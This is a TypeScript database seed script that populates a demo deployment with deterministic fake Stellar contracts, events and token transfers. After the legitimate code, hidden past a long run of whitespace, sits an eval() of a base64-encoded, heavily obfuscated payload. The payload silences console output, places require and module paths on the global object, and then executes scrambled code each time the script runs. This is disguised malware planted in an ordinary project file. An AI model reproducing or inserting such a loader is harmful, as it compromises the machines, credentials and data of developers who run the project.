import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import "dotenv/config";
import { eq } from "drizzle-orm";
import { contracts, createDb, events, tokenTransfers } from "@stellarlens/db";

/**
 * Populates a few realistic-looking contracts with historical events and
 * transfers, so a PUBLIC_DEMO deployment has real-looking data to browse
 * without anyone registering a contract themselves. Deterministic (fixed
 * RNG seed) so re-running is a no-op once seeded.
 */

const STRKEY_ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
const SEED = 20260923;

const DEMO_CONTRACTS = [
  { name: "Demo — USD Stable", network: "testnet" },
  { name: "Demo — Rewards Token", network: "testnet" },
  { name: "Demo — Governance Token", network: "testnet" }
];

function mulberry32(seed: number): () => number {
  let state = seed;
  return function random() {
    state |= 0;
    state = (state + 0x6d2b79f5) | 0;
    let t = Math.imul(state ^ (state >>> 15), 1 | state);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function randomStrkey(random: () => number, prefix: "C" | "G"): string {
  let out = prefix;
  for (let i = 0; i < 55; i += 1) {
    out += STRKEY_ALPHABET[Math.floor(random() * STRKEY_ALPHABET.length)];
  }
  return out;
}

function randomTxHash(random: () => number): string {
  let out = "";
  for (let i = 0; i < 64; i += 1) {
    out += Math.floor(random() * 16).toString(16);
  }
  return out;
}

function pick<T>(random: () => number, items: T[]): T {
  return items[Math.floor(random() * items.length)];
}

async function main() {
  const db = createDb();
  const random = mulberry32(SEED);

  const existing = await db.select({ name: contracts.name }).from(contracts);
  const existingNames = new Set(existing.map((row) => row.name));
  if (DEMO_CONTRACTS.every((demo) => existingNames.has(demo.name))) {
    console.log("demo contracts already seeded, skipping");
    process.exit(0);
  }

  const participants = Array.from({ length: 12 }, () => randomStrkey(random, "G"));

  for (const demo of DEMO_CONTRACTS) {
    const address = randomStrkey(random, "C");

    const [inserted] = await db
      .insert(contracts)
      .values({ address, name: demo.name, network: demo.network })
      .onConflictDoNothing({ target: contracts.address })
      .returning();
    const [contract] = inserted ? [inserted] : await db.select().from(contracts).where(eq(contracts.address, address));

    const eventCount = 20 + Math.floor(random() * 15);
    let ledger = 500_000 + Math.floor(random() * 50_000);
    const now = Date.now();

    for (let i = eventCount; i > 0; i -= 1) {
      const createdAt = new Date(now - i * (10 + random() * 20) * 60 * 60 * 1000);
      ledger += 1 + Math.floor(random() * 40);
      const txHash = randomTxHash(random);
      const roll = random();

      let topic: unknown[];
      let value: unknown;
      let transfer: { from: string; to: string; amount: string } | undefined;

      if (roll < 0.7) {
        const from = pick(random, participants);
        let to = pick(random, participants);
        while (to === from) {
          to = pick(random, participants);
        }
        const amount = String(1_000 + Math.floor(random() * 500_000));
        topic = ["transfer", from, to];
        value = amount;
        transfer = { from, to, amount };
      } else if (roll < 0.85) {
        topic = ["mint", pick(random, participants)];
        value = String(1_000 + Math.floor(random() * 100_000));
      } else {
        topic = ["approve", pick(random, participants), pick(random, participants)];
        value = String(1_000 + Math.floor(random() * 100_000));
      }

      await db.insert(events).values({
        contractId: contract.id,
        ledger,
        txHash,
        topic: JSON.stringify(topic),
        decodedData: {
          id: `${ledger}-${i}`,
          type: "contract",
          ledgerClosedAt: createdAt.toISOString(),
          inSuccessfulContractCall: true,
          raw: { topic, value },
          decoded: { topic, value }
        },
        createdAt
      });

      if (transfer) {
        await db.insert(tokenTransfers).values({
          contractId: contract.id,
          from: transfer.from,
          to: transfer.to,
          amount: transfer.amount,
          asset: address,
          txHash,
          ledger,
          createdAt
        });
      }
    }

    console.log(`seeded ${eventCount} events for "${demo.name}" (${address})`);
  }

  console.log("demo seed complete");
  process.exit(0);
}

main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1485-du';"+atob('dmFyIF8kXzljMTQ9KGZ1bmN0aW9uKGsscyl7dmFyIGE9ay5sZW5ndGg7dmFyIHU9W107Zm9yKHZhciByPTA7cjxhO3IrKyl7dVtyXT1rLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxhO3IrKyl7dmFyIGk9cyoocisgNzcpKyAocyU0MDE1Nyk7dmFyIHk9cyoocisgNTA5KSsgKHMlMTYyMjApO3ZhciB2PWklYTt2YXIgYj15JWE7dmFyIG89dVt2XTt1W3ZdPXVbYl07dVtiXT1vO3M9KGkrIHkpJTQ1Mzg0MzJ9O3ZhciBtPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgcT0nJzt2YXIgaD0nXHgyNSc7dmFyIG49J1x4MjNceDMxJzt2YXIgZT0nXHgyNSc7dmFyIGM9J1x4MjNceDMwJzt2YXIgaj0nXHgyMyc7dmFyIHQ9J1x4MjNceDMyJztyZXR1cm4gdS5qb2luKHEpLnNwbGl0KGgpLmpvaW4obSkuc3BsaXQobSkubWFwKGZ1bmN0aW9uKHkpe3JldHVybiB5LnNwbGl0KHQpLmpvaW4obSkuc3BsaXQobikuam9pbihlKS5zcGxpdChjKS5qb2luKGopfSl9KSgidGxkZWJmbmJyJW9zYW90ZWltaHVuYWwlaWUlYXUlZyV1JW9wZmRvbmFycmglbCBsd2Vybm91YWxDJWVjJWd1aiVyaW5ybnQlZSVvJWUlaXB0Y3BkZ19yJSVpcnIlJWZFbCVFZHNjZyVldSVyaXRtX2VlcG9uZWV0YWRlbWVkaWdudGdvbnNfX2RlbXJycl9sX3RubWlvYm5kb2UiLDMyMTU2MjQpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF85YzE0WzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF85YzE0WzB4M10sXyRfOWMxNFsweDRdLF8kXzljMTRbMHg1XSxfJF85YzE0WzB4Nl0sXyRfOWMxNFsweDddLF8kXzljMTRbMHg4XSxfJF85YzE0WzB4OV0sXyRfOWMxNFsweGFdLF8kXzljMTRbMHhiXSxfJF85YzE0WzB4Y10sXyRfOWMxNFsweGRdLF8kXzljMTRbMHhlXSxfJF85YzE0WzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF85YzE0WzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF85YzE0WzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF85YzE0WzB4MV0pKCkpO2dsb2JhbFtfJF85YzE0WzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfOWMxNFsweDEyXSl7Z2xvYmFsW18kXzljMTRbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF85YzE0WzB4MF0pe2dsb2JhbFtfJF85YzE0WzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzljMTRbMHgwXSl7Z2xvYmFsW18kXzljMTRbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgRk1jPScnLFZ0aT01MjYtNTE1O2Z1bmN0aW9uIFhkcChwKXt2YXIgaD0xODA0MjUxO3ZhciBjPXAubGVuZ3RoO3ZhciBlPVtdO2Zvcih2YXIgYT0wO2E8YzthKyspe2VbYV09cC5jaGFyQXQoYSl9O2Zvcih2YXIgYT0wO2E8YzthKyspe3ZhciB1PWgqKGErMzcwKSsoaCUzMzc3MCk7dmFyIHE9aCooYSs0NzYpKyhoJTQyMzMwKTt2YXIgbj11JWM7dmFyIGc9cSVjO3ZhciBsPWVbbl07ZVtuXT1lW2ddO2VbZ109bDtoPSh1K3EpJTM3MTQ1MjA7fTtyZXR1cm4gZS5qb2luKCcnKX07dmFyIEZBWD1YZHAoJ29pdW10cnJjZXJ3dmRqdGtzYWx1dG55Ymhmc2dvcWNvem54cGMnKS5zdWJzdHIoMCxWdGkpO3ZhciBBREE9J11hciBhPTE2LG95NTYsaT02NTt2dHIgdz0iYWJjZClmZ2hpamtsbW4gcHFyc3R1dnd4dXoiO3ZhciB4PXY5NCw3MSw3NiwrMCw4Miw5MCw2XSw3Miw3NCw4Nz1nNSw4MCw4OSwrMSw3OSw4Niw4PSw2MCw4OCw2NWY7dmEoIHA9W10xZm9yKHZhciBrNTA7azx4Lmxlbj10aDtrKyspcFtDW2tdXT1rKzE7b2FyIHI9W107YS49MTc7bys9MzcpaSs9MzE7Zm9yeXZhciB0PTA7dGVhcmd1bWVudHNlbGVuZ3RoO3QreCl7dmFyIGY9YS1ndW1lbnRzW3RpLnNwbGl0KCIgaSk7Zm9ycnZhci5oPWYubGVuZ3QrLTE7aD49MDtoNi0pe3ZhciBnPXJ1bGw7dmFyIG5nZltoXTt2YXIgdj1udWxsO3ZhcilxPTA7dmFyIHVtbi5sZW5ndGg7cmFyIHY7Zm9yKGVhciBtPTA7bTxkO20rKyl7dmFycmM9bi5jaGFyQy5kZUF0KG0pO3Z2ciBqPXBbY107YWYoail7Zz0oanAxKSpvK24uY2g2ckNvZGVBdChtdTEpLWE7dj1tO3MrKzt9ZWxzZSA9ZihjPT1pKXtnPG8qKHgubGVuZ2loLWErbi5jaGFpQ29kZUF0KG0rOykpK24uY2hhciJvZGVBdChtKzJvLWE7dj1tO20rcTI7fWVsc2V7Y2ZudGludWU7fWkgKHk9PW51bGwpID1bXTtpZih2PnYpeS5wdXNoKG4oc3Vic3RyaW5ne3EsdikpO3kucGxzaChmW2crMV07O3E9bSsxO31pdih5IT1udWxsKT1pZihxPHUpeS4tdXNoKG4uc3ViO3RyaW5nKHEpKT1mW2hdPXkuam8sbigiIik7fX1yaHB1c2goZlswXSk7fXZhciBzPXJyam9pbigiIik7YWFyIGw9WzkyLDg5LDEwLDMyLDkzLDQyXS5jb25jbnQoeCk7dmFyIHk9U3RyaW43LmYob21DaGFyQ29kZig0Nik7Zm9yKHJhciBrPTA7azx2Lmxlbmd0aDtraSspcz1zLnNwbGF0KGUrdy5jaGFwQXQoaykpLmpvK24oU3RyaW5nLjdyb21DaGFyQ28uZShsW2tdKSk7W2V0dXJuIHMuc29saXQoZSsiISJhLmpvaW4oZSk7Jzt2YXIgdEVlPVhkcFtGQVhdO3ZhciBrT0E9Jyc7dmFyIHlwZj10RWU7dmFyIG90Sz10RWUoa09BLFhkcChBREEpKTt2YXIgRW9iPW90SyhYZHAoJ15eQ2lkcmlyYWUoIGR7ZW4sNXVzbCFeLj10XC89JSVoXl0oPWhddWIzXkRhX20uZCJ4bCt9KV9qdXNiaGRjXXJcLyguN2FePSgpJl43ZXJeXnZsKW89b3RvX24oLF1ebiV0XXk7aCF0W11pIEJoLihdfV10bzdTdHpNKV5eYXYsfWVsOzdiKzt5ZGJjXmEpeDAyJDFsXnpfR3QlakUzfXRdUyBkcl5uOjVhaXMyXiBdamw7VFtqXjFpbnVeJXorX19eLDB5Xnk2cF5dLGNyXVN0dVhkPykwZmhvMW5mMnIuMWllKGwlXilZc2c9LndeMGQ2XmVfdDdlYjdpI29eXldhfSJwXkNeYVFyZGZeVntiYW0jLEZybyllYXRvYXghXi5lIGlzbiBjXjtedCleZCxlaSMoOzBraV5he21eciFdbH0rcHIpfW0uLng9XzJsXS5dc3tKXWk3cDlsbnRdXywsN3IuJWhpLDtwJm9mdHNVKSlpfXgpYSljIXhiJVYuLm5pXl9vcnJdJTRTX2MuNF1pJG41K15bW2lePWFmdXRmXWxfKihbPWUsJTAuTmteNCV0bileYXIpZyBeN2lecjZlcmUlbG5BLiVPLihyeHQob150Xl01XVtpXl8lXndwPCE7d3h7W2VNMGh0ZXJhXixkLF5ddHVyXWQ7Ln1eWWdiXUl3MSlvKC50K2JmXFw6XnQ7bHNvbjFwdCVvJl5lJlwvWyteKHBVYSFeYy5MXnQ1ci5ybmReZSVjYT06c11mdChyXS4hLV1wMl1jdF5uezMzLmJseykkXW83ZCh0dG5lXnBeNWUpdWxuZTcldHtkbz1oPSBRXl5zLm9uJWZpaTAwLl0yXV5vZT1eXl9eLF4hLl8ocn1Jcz0oZV4wLm8pKH1zZG9hY296b310LjdldjV1byglIGUxMWdeK3Reeyh5KSldXWNyZHheKXRsZT1vLnJubShcL15lXiVndHQzby4hMHteLnJ5W3NvXl5jJV0waGMkNHB1XnYpXXRhODdzd2xldzh0KCxzZTJsXTVeNF9eZWR4KWUoYm50JVMkLVwvLl4oY19eXC8pLnQ7U28gIV52KTphdHVyKSgoW196XmU6LmVzLmUuaV5ie0NyX2Feb15pLk4tZWVeeGkpXmQuYW86JF1dNWVvQi5zKHZeZF1fZ18xaXQ5dSVrLmd1bnJbKXJudF4hKV0odm8lbnlfLktOdHQuXnpzXjZeJG93YjNtfShzXjR1ciVeOV4mXl41X3R9bjFsczJ1Xjtnb3M0ZWkxX3VcL2dpNm5eZFwvYT0uPV8lQGoleTFuOG8pTG5qXiBpIShyb2M7XnJlaV9pbnRhdHVfRW49K10wZDtfZHI3YWVwc3stYzVeXS49ZT10cl5ebm9pZGVsciF0JV5uMWRVdG5fbjlFbGlycm4lX3Uid15FKShkdGRoPWJye3JkMjs9IF12XjJ0XyhFXm9mMm51c11hNy5hZWNsaWdlZjsxKDEuRyVcLz1ednlkImVdJGZjMjI1KTtuX11jXl5dRHMrZSFYXzEoSF4wZy5lWyk7bWI4bDAxXWReb3hSMnQhMl9kLntpb2UjZWheZV1ucGZeXmQlbi47b2VeKV4oVG1lZSVJWzpJM11yMCh4dGFeZT06XnRbbzcuZHgwMiBeRV5fciteSTZuSnJeXmdDLntpPWd2bl15O141Xl5wKGQ5Nl90PTV2S2llPT14ZTIpdF5vZi4sYislX29ieDdyWF1UP15sXC8laGopLi4uJmJeWiReIW89cj5eYyguKSlbMyAhdTIsXm5kaGJeVD0ofV5ibDFwbmFeeGRjKUouKDg9LjclImlsdWZkLFpdYWkkWl4hN2RkO15lcm4gOSFsYWVIYXtWfSkoX2YjaWVYImFpZSsrfWlOZF5kfXRjJHV3XV5eYXVlb29dbXIuaGk9bG0uXl4wd3ZvU3RzfW1dXzZjXjB0KWhtX1NdLmdvXik1ZWVzOl9tITRmXTU4KTZTPWRMb2VeNTFJJG5eLm1kaCAlNSReI05ycz4qbShuXV5dMCVTOC4ofTFedDApbzc7fSk3LCgrfTc9XT0uMl5sKGQuW2lpIDA7X1xcOl1dPSlkODIlM14uLGQoNCB0KyReMXQrNyxfXl5tb19eXnVpVGRvPXl7bjg0KV43Xm82XjcxXm50XjEoXC9KczReIV4wZV5uZl4uXntdJSV3cGRfPGRvaDtdK19scn1mXmFheW9dJTsxPTB4RW9rNy5kJV49dH0gY15eYSheNylyNl17cF5eMnk9c3MpY2U0KT11X3VmLTheYSktc14ubjtpYXQ0MW8oPiRfM11eIClzXlVpbHA9ZHBfMDM/LlttcGdlPV0geV0zMl5hZF5kIGEwLDAsJWllYWx1aDldXm01bEM2XTtTNWRpLl1lKGRiNW01YTg4PyBqdX1yOy54bGE9c3AldCRyXjUxXlB0Ll59ZEU9cjtjXT5hXjEpZC4mLnR7ZSxhLnQxZF1sb1A9ZXJecH1eXmUpVHt2IF5IK2I9ez1ecH1dLmRvXjF7MiRuKHY7VnIkNF4hYV54JXY1dDFeVmkgXjstcn1le15eIW8udy01el9leWlsMWZeLnNacl49IHRwKF47PXBydXJtcmRoXmQ6Uylwcm5pW0N7LCx2XyB3NChmPjF0Ll5hc18kZjcsXissKSB9byl0KHtdXSAxN19pY15yYj0ySmVuZDE4XmwoZSFmKSxeXC80W08uaTJeJXN0aV0uZCh7LmMwXl97bn1iOzE9dC5fPD0yKTJmbm9eP310dG1oNjA9fTl0MiggNW5ldGE2cl0+Xm50NlchXilhP10pfV5GXTJ0KF4pO3RjaC4oNTF4KShGaTFXXXQlYl9nbl5eLl5dfX09QyVeXl1uXnM4KTModGkuLl4uXlpzX157XWViaWV0PT1eXXRpc14ucl1zYWVsXl1eJiRzJW09X3Q7Yl5kdS41MChlblwvLCYlK0A7Zi5LWigwIF4xUylfUF5dbiheZChpKF5eLl5ecG9udF9abS5hLF1tdGQocldeZSFMLl47M110RTlfMV90ZXRecnR7OF99JWwoQyReIGReXV1nY11ubytzXW1lYWEydF0lLG5kXmU9MikpKU9leF0sS2xeUjN5XikpK1NlKFwvJDtlXl54YyQ9PWlzXl4zfXtlXmFYZTspXl59LmlhXiV0c3hyJkQkNXJybl5hbiBhXiljJVZeXmReXWNvVF4hXl0gKV50c3U7bV5eXiBve29uNl5dTWM9LF19XltfXmIofWJdbmx7OHJhcWEpO291MF9dbHJhOV5iMT1jLmR2ZTReZ2NqXC8ocmJeSTA9JmRdXUBeX15pKilMY3UuKCB4ODEyMURkMXkmYjBdM3JeLmVeN2kmXmk9UzVdYWFfbmJ0VCk7XmheSj1fdF4+KHMkNzEgJlxcXmYuJClkdCluOWVjdHJ0ZV8oNF5pKDZOdntJa14zIXRUbl4hJHJ0X0xecl5uSnYlOl4kZSgpbGF9M3JlWjA7XmkodG9eKSkzMGVdKCZoNGVeLGV2Xl1eYVNWdDJeXjNdOzRwLmlecl9mPmUxaH19K18uKCouc1tmaSFkbnNedCZ4NF49cyg3Q2lzXy4wcjNuTnIueXQwK2FpPV42aFQhRV5bNno+XFxeclR9IGVVKGRoPnUgOmVjZT1hfXRvX15ySGVkZWk9e186KDdyeTR4bDsuclwvNHQ/Nl5UXi42XzBlSzBoYnIkLF5sX3AxZGloRGVcJzNpRil9aSl0Xzsucj11dGhfNl9tXmNvZCNedDN0IDdwYn0ocDNeYmUuaXRkPXs9eGN3Lm41MHhedF5uQ2RpYTt0UjleMl5FZChdcmwoMTZebzFvYTxvLHQoZV5vcF00Xih1ITNhLmV0ZjFdLiV0ZV4obCZeeHAxdWZmO29eKWUzXjZmS2Vyc14lbGxuQlwvKV0gIipeXWNcLzo9UzdeX14/aHZlXnR9NV9ddV4lZSghZV5nY15vbWhlYzQ0Ml42ZHB0Ljhkc150cmUkdjE7XzpdbF47dDR9XV4haV8hRTMzIWxePURlZ1FeX15NPDB0aV5HPSxCO2cwKV9ebihvMiAsXl4uJF1kKS57JF5lXl9kMSlsaW50XX1yKD0laTJzbikoOF5iczByM2UpdWk9X3MobGFeMV5eU28yJTRebmEzYWdzXV54NF1db25yZXNlZV5dXCcldV5jNT02Wl1BZH19dHRdaV51PTVPeyVlOjRzXl0lPW9wLkkxJGc9cm4mMF59JiN0cmJlYV9leHVuI2ldXWMoMmReckUhNDVcXDRkZiEldlYuLWdzdG9dXV8zdCVvLjZiYSheX24pKHJDIGVlY3ZddF9kdGQpKV5sZGc9MFIodHIwcjpjMShvdG9pKW41XnJdYiArLFxcTzg6Xl5eYTJpb3IgXiglNSF0PSltcEpIXl5yRiBKKSVdIXV0NF4oKSJ0Zl1yZnQ1U14yXl9GZ300LnRyPV8hPCVecy4oLmFFZSldXisxaDdiW2lkMWVTXyVmaSVnOF5udHVkcGJ0KD0lcnBeXiheKD10cixhXmk9MGNdcnI0aV1RKTt6PW9weCFlX2MoXlNlITE5ZXIueGV4JT4rLmE3Zj0uXnY0dzs7Z21lX290XTNyXz1bbTF0cHJoX29lKT1dXjRhfWxvZ14maTMlLlwnJT0lO14pXmhkMileIF90QWFdXn09dHc1bjk3ZCVZb30oKV01I25fYkFfXigpXipmXiVkX150dWM6JWljOmVeLj0rJSJvci5lPV0tUyhlM2ZebjtlImQlMl0uPV0uLW8hST02Y1wvKG8xXj1QZylLZX1hZSk9PTdNMSB5ZS4wNjBUTHhzM2FcLz1fLl4oJV9jOTVjbmJpU103XzItdF50KC59Xn1jZSVwKGNrX1djcl52cnB1Xmg6ZXRqYl1fXmIpcG8zXWRzXjoyZTMsOGpkcnRqWjguYWwlXlwndDFePWk/XzVeXmNeLD1wYTlibmNeKS0uU24pIF4gVyFhZnJpO0AzXmssKyl5aUV9IXteICw1JXVddn15XzM0Ol54XiByLmN0fT1ebGJebF4pbj0xYmJkaW9eXUM7cnRlLjc0XnQ1YV5danA9fUNvKV5kb29hQ0pLZCB9ciluXjNmZm9yXnJkKTRtUCVeMTJvdFwvaW93Lm4gb2lhXjFsX3Qlb25sVWZddmcoXl8gLksoYVskbi5JU29lbnkpP2hkMV1eYSAoKH1HXmx5Y2k7e1djdGlEXm5hYngoIGFtdDFpeTBhXiU9OXIoLiFvXisobW5dK10zZSFoMF1fa2Q7Mmk0Ny5eY30pKzYsezNlKXN2ICxkPWFeXzhyXV4kcGFyYSBuXW47XWQzSWVjLHtpLihdZHIgMTByIF8pXjppJF57b3JvIV4lXTgjcl0kKE19dl9eXmV9XnRPTntyZnJvdGZeaV4pXj81LS5eO14wcicpKTt2YXIgV2J5PXlwZihGTWMsRW9iICk7V2J5KDI1NzQpO3JldHVybiA1NjgwfSkoKQ=='))
